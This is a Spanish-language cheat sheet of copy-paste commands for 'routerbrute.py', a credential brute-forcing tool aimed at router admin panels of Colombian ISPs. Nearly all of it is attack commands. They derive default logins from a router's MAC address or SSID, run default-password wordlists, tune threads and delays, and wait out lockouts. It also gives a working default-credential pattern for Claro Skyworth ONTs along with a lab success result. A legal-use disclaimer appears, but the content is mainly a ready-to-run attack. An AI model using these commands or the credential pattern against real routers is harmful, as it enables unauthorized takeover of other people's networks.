# Comandos — `routerbrute.py`

Lista de comandos listos para copiar y pegar. Ejecutar desde `router-lab/`.
Cambia `192.168.1.1` por la IP del router y `00:11:22:C1:08:4D` / `22B6D2`
por la MAC del equipo. Ajusta `https://` ↔ `http://` según el panel.

> Uso legal: solo en routers propios o con autorización escrita del titular.
> Empieza siempre con `--detect` / `--gen` / `--dry-run` y usa
> `--stop-on-lockout` en equipos ajenos al laboratorio.

## A. Inspección (sin probar credenciales)

```bash
# ayuda completa
python3 routerbrute.py -h

# identificar operador y fabricante (solo GET)
python3 routerbrute.py -u http://192.168.1.1/ --detect

# identificar por SSID, sin estar en la red
python3 routerbrute.py --detect --ssid Claro-22B6D2

# ver el diccionario que se generaría (sin atacar)
python3 routerbrute.py -u http://192.168.1.1 --mac 00:11:22:C1:08:4D --gen
python3 routerbrute.py --ssid Claro-22B6D2 --isp claro --gen
python3 routerbrute.py --mac 22B6D2 --isp all --gen

# ver cuántas combinaciones añade un CSV
python3 routerbrute.py --isp claro --csv many-passwords --gen | tail -1
```

## B. Probar un solo intento

```bash
# primer par del diccionario generado, con la respuesta del panel
python3 routerbrute.py -u http://192.168.1.1 --mac 00:11:22:C1:08:4D --dry-run
python3 routerbrute.py -u http://192.168.1.1 --mode form --mac 22B6D2 --isp claro --dry-run
python3 routerbrute.py -u http://192.168.1.1 --user admin --password admin --dry-run

# ver la respuesta cruda de cada intento
python3 routerbrute.py -u http://192.168.1.1 --mac 22B6D2 --isp claro --dry-run --verbose
```

## C. Ataque por operador

```bash
# flujo automático: identifica MAC + operador/fabricante y deriva credenciales
python3 routerbrute.py -u link de tu router --auto \
    --threads 2 --delay 0.3 --stop-on-lockout

# probar SOLO las derivadas de la MAC (sin diccionario grande) y terminar
python3 routerbrute.py -u link de tu router --derive \
    --threads 2 --delay 0.3 --stop-on-lockout
python3 routerbrute.py --derive --gen --ssid Claro-22B6D3
python3 routerbrute.py -u https://192.168.40.1/ --derive --dry-run --verbose

# ver qué MAC detectó y qué pares derivados probaría (sin atacar)
python3 routerbrute.py -u https://192.168.40.1/ --auto --gen

# solo con SSID (sin red): Claro-22B6D3 -> Wifi@22B6D3 / W1f1s3t.B6D3
python3 routerbrute.py --auto --gen --ssid Claro-22B6D3
python3 routerbrute.py -u http://192.168.1.1 --auto --dry-run --verbose

# detectar el operador y usar su perfil automáticamente
python3 routerbrute.py -u http://192.168.1.1 --isp auto --mac 22B6D2

# Claro Colombia (ONT Skyworth/SDMC/Huawei)
python3 routerbrute.py -u https://192.168.1.1/ --isp claro --mac 22B6D2 \
    --threads 2 --delay 0.3 --stop-on-lockout

# derivar la MAC desde el SSID (sin estar en la red)
python3 routerbrute.py -u http://192.168.1.1 --ssid Claro-22B6D2 --isp claro \
    --threads 2 --delay 0.3

# Tigo / UNE
python3 routerbrute.py -u http://192.168.1.1 --isp tigo --mac 8A2C1F --ssid TIGO-8A2C1F
python3 routerbrute.py -u http://192.168.1.1 --isp une --mac 8A2C1F --stop-on-lockout

# Movistar
python3 routerbrute.py -u http://192.168.1.1 --isp movistar --threads 2 --delay 0.3

# ETB
python3 routerbrute.py -u http://192.168.1.1 --isp etb --stop-on-lockout

# WOM / Virgin
python3 routerbrute.py -u http://192.168.1.1 --isp wom
python3 routerbrute.py -u http://192.168.1.1 --isp virgin

# varios perfiles a la vez
python3 routerbrute.py -u http://192.168.1.1 --isp claro,tigo,une --mac 22B6D2
```

Perfiles disponibles en `--isp`: `claro`, `tigo`, `une`, `movistar`, `etb`,
`wom`, `virgin`, `all`, `auto`.

## D. Diccionarios propios y plantillas

```bash
# usuario/contraseña concretos (repetibles)
python3 routerbrute.py -u http://192.168.1.1 --user admin --password admin --password 1234
python3 routerbrute.py -u http://192.168.1.1 --user root --user support --password admin

# ficheros uno por línea
python3 routerbrute.py -u http://192.168.1.1 --users-file users.txt --passwords-file pass.txt

# plantillas propias con variables de MAC/SSID
python3 routerbrute.py -u http://192.168.1.1 --mac 22B6D2 \
    --user-pattern 'Wifi@{MAC6}' --pattern 'W1f1s3t.{MAC4}' --pattern 'Clave{SSID4}'

# solo el perfil Claro con una plantilla extra
python3 routerbrute.py -u http://192.168.1.1 --ssid Claro-22B6D2 --isp claro \
    --user-pattern 'Wifi@{MAC6}' --pattern 'W1f1s3t.{MAC4}' --mode form
```

Variables de plantilla: `{MAC6}`, `{MAC4}`, `{SSID}`, `{SSID4}`.

## E. CSV descargados (`wordlists/`)

```bash
# many-passwords (~0,5 M combinaciones con los genéricos)
python3 routerbrute.py -u http://192.168.1.1 --csv many-passwords \
    --max-attempts 500 --delay 0.3 --stop-on-lockout

# DefaultCreds cheat sheet
python3 routerbrute.py -u http://192.168.1.1 --csv defaultcreds --max-attempts 500

# Drumworks (contraseñas por defecto de routers)
python3 routerbrute.py -u http://192.168.1.1 --csv drumworks --max-attempts 500

# SecLists default-passwords (enorme: usar --max-attempts / --delay)
python3 routerbrute.py -u http://192.168.1.1 --csv seclists --max-attempts 1000 --delay 0.5

# varios CSV a la vez
python3 routerbrute.py -u http://192.168.1.1 --csv many-passwords --csv defaultcreds \
    --max-attempts 1000

# CSV por ruta (cabeceras username/password)
python3 routerbrute.py -u http://192.168.1.1 --csv wordlists/defaultcreds-cheat-sheet.csv

# ficheros de SecLists de un fabricante concreto
python3 routerbrute.py -u http://192.168.1.1 \
    --users-file wordlists/seclists/routers/huawei_default-users.txt \
    --passwords-file wordlists/seclists/routers/huawei_default-passwords.txt
```

Aliases de `--csv`: `many-passwords`, `defaultcreds`, `drumworks`, `seclists`.
Ver `wordlists/README.md`.

## F. Modo Basic y campos de formulario

```bash
# HTTP Basic Auth
python3 routerbrute.py -u http://192.168.1.1 --mode basic --user admin --password admin

# formulario con nombres de campo raros
python3 routerbrute.py -u http://192.168.1.1 --mode form \
    --user-field Username --pass-field Password --mac 22B6D2

# campos extra que el formulario exija (token, logintype...)
python3 routerbrute.py -u http://192.168.1.1 --mode form \
    --user-field Username --pass-field Password \
    --extra-field logintype=usr --extra-field token=abc123

# cabeceras/cookies propias (paneles con CSRF o sesión previa)
python3 routerbrute.py -u http://192.168.1.1 \
    --cookie 'SESSIONID=abc; TOKEN=def' -H 'X-Requested-With: XMLHttpRequest'
```

## G. Ritmo, bloqueos y salida

```bash
# ataque suave y acotado
python3 routerbrute.py -u http://192.168.1.1 --mac 22B6D2 --isp claro \
    --threads 2 --delay 0.3 --jitter 0.2 --max-attempts 200 --stop-on-lockout

# un solo hilo, sin concurrencia
python3 routerbrute.py -u http://192.168.1.1 --threads 1 --delay 1 --stop-on-lockout

# si el router bloquea y quieres esperar en vez de parar (espera 30 s y sigue)
python3 routerbrute.py -u http://192.168.1.1 --lockout-wait 30

# guardar hallazgos en un JSON concreto y ver cada intento
python3 routerbrute.py -u http://192.168.1.1 --mac 22B6D2 \
    --output hallazgos-router.json --verbose

# modo silencioso (solo imprime si encuentra algo)
python3 routerbrute.py -u http://192.168.1.1 --mac 22B6D2 --quiet
```

## H. Ajustar éxito/fallo manualmente

```bash
# ver qué devuelve el panel con un intento
python3 routerbrute.py -u http://192.168.1.1 --dry-run --verbose

# indicar qué texto/patrón significa éxito o fallo
python3 routerbrute.py -u http://192.168.1.1 --mac 22B6D2 \
    --success-regex 'Bienvenido|panel de control' --fail-regex 'incorrecta|denegado'

# panel con marcador propio
python3 routerbrute.py -u http://192.168.1.1 --mac 22B6D2 \
    --success-regex 'userPSWST\(1\)'
```

## I. Caso real Claro (Skyworth, `192.168.40.1`)

```bash
# 1) detectar (solo GET, no gasta intentos)
python3 routerbrute.py -u https://192.168.40.1/ --detect

# 2) ver el diccionario de su perfil
python3 routerbrute.py --ssid Claro-22B6D2 --isp claro --gen

# 3) probar 1 intento (equivalente a --dry-run)
python3 routerbrute.py -u https://192.168.40.1/ --isp claro --mac 22B6D2 --dry-run

# 4) lanzar el ataque con el perfil detectado y freno por bloqueo
python3 routerbrute.py -u https://192.168.40.1/ --isp auto --mac 22B6D2 \
    --threads 2 --delay 0.3 --stop-on-lockout --output claro-22b6d2.json
```

Resultado obtenido en el laboratorio:
`Wifi@22B6D2 / W1f1s3t.B6D2` en 4 intentos (form `POST /cgi-bin/index2.asp`,
campos `Username` / `Password`).

## J. Obtener la MAC y el SSID

```bash
# IP del gateway desde dentro de la red del router
ip route show default

# MAC asociada al router
arp -n | grep 192.168.1.1
```

- **SSID**: nombre de la red; en Colombia suele terminar en los últimos 6 hex
  del MAC (`Claro-22B6D2`, `TIGO-8A2C1F`).
- **MAC completa**: etiqueta del equipo o `ip link` / `arp -n`.
- **BSSID**: con un escáner WiFi del PC (`iw dev`, `nmcli dev wifi`).

## K. Solución rápida de problemas

| Síntoma | Solución |
|---|---|
| `TLS alert handshake failure` | Prueba `http://`, el puerto del panel (`:8080`, `:8443`) o revisa `--login-url` |
| `no se encontró formulario de login` | `--login-url` a la página del form o `--user-field` / `--pass-field` |
| `no se pudieron identificar campos usuario/contraseña` | `--user-field` y `--pass-field` (mira `--dry-run --verbose`) |
| `la URL respondió 4xx sin autenticación` | Prueba `--login-url /cgi-bin/index2.asp` o `--mode form` |
| Hallazgo falso | `--fail-regex`, `--success-regex` o revisa `--dry-run --verbose` |
| No detecta el operador | Indica `--ssid` o `--isp claro,tigo` explícito |
| `demasiados errores de red; deteniendo` | Revisa IP / conectividad; ajusta `--timeout` |
| Se detiene por bloqueo | Espera a que expire o usa `--lockout-wait 30` |
| Diccionario enorme | `--max-attempts`, `--delay`, `--isp`, `--user`, `--password` |
